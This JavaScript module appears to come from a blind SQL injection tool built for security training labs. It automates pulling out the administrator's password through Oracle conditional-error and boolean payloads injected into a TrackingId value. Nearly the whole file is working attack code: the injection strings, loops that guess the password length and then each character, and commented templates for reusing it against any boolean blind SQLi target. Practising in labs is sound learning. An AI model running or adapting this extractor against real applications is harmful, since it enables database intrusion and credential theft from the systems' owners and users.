import { sendBooleanRequest } from "./requester.js";
import { config } from "./config.js";

/*
    IMPORTANT:
    Insert your authorized boolean SQL condition
    inside these builder functions.
*/

function buildLengthPayload(length) {

    //* Lab 12: Blind SQL injection with conditional errors
    return `xyz'||(SELECT CASE WHEN LENGTH(password)=${length} THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'`;
    //TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>3 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'

    /*-------------------------------------------------------*/
    //*Lab 11: Blind SQL injection with conditional responses
    //return `xyz' OR (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)=${length})='a`;

    /*-------------------------------------------------------*/
    //* template for any boolean-based blind SQLi
    //return `YOUR_BOOLEAN_LENGTH_CONDITION_${length}`;
}

function buildCharacterPayload(position, char) {

    //* Lab 12: Blind SQL injection with conditional errors
    return `xyz'||(SELECT CASE WHEN SUBSTR(password,${position},1)='${char}' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'`;
    //xyz'||(SELECT CASE WHEN SUBSTR(password,2,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'

    /*-------------------------------------------------------*/
    //*Lab 11: Blind SQL injection with conditional responses
    //return `xyz' OR(SELECT SUBSTRING(password,${position},1) FROM users WHERE username='administrator')='${char}`;

    /*-------------------------------------------------------*/
    //* template for any boolean-based blind SQLi
    //return `YOUR_BOOLEAN_CHARACTER_CONDITION_${position}_${char}`;
}

export async function discoverLength() {
    console.log("Discovering length...");

    for (let i = 1; i <= config.maxLength; i++) {
        
        const payload = buildLengthPayload(i);
        const result = await sendBooleanRequest(payload);

        console.log(`Length > ${i}: ${result}`);

        if (result) {
            console.log(`✔ Length found: ${i}`);
            return i;
        }
    }
    throw new Error("Length not found within max range");
}

export async function extractValue(length) {
    console.log("Extracting value...");
    let extracted = "";

    for (let position = 1; position <= length; position++) {

        for (let char of config.charset) {

            const payload = buildCharacterPayload(position, char);
            console.log(`Payload .... ${payload}`);
            const result = await sendBooleanRequest(payload);

            if (result) {
                extracted += char;
                console.log(`Position ${position}: ${char}`);
                break;
            }
        }
    }
    console.log("✔ Extraction complete");
    return extracted;
}
